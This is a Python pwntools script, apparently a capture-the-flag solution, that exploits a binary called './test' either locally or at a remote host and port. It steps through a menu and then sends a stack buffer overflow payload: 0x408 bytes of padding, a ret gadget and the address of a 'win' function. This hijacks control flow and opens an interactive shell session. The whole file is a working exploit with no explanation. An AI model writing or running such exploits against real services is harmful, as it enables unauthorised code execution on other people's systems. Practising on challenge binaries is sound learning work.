from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./test"
exe = ELF(_path)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

chall = conn()

def check():
    chall.interactive()
    exit()

_win = 0x401740
_ret = 0x40101a
def _op(payload):
    chall.sendlineafter(b'>', payload)

def main():
    _op(b'1')
    _op(b'0')
    _op(b'0')
    _op(b'1337')
    payload = flat({0x408: p(_ret) + p(_win)})
    _op(payload)
    check()

if __name__ == "__main__":
    main()
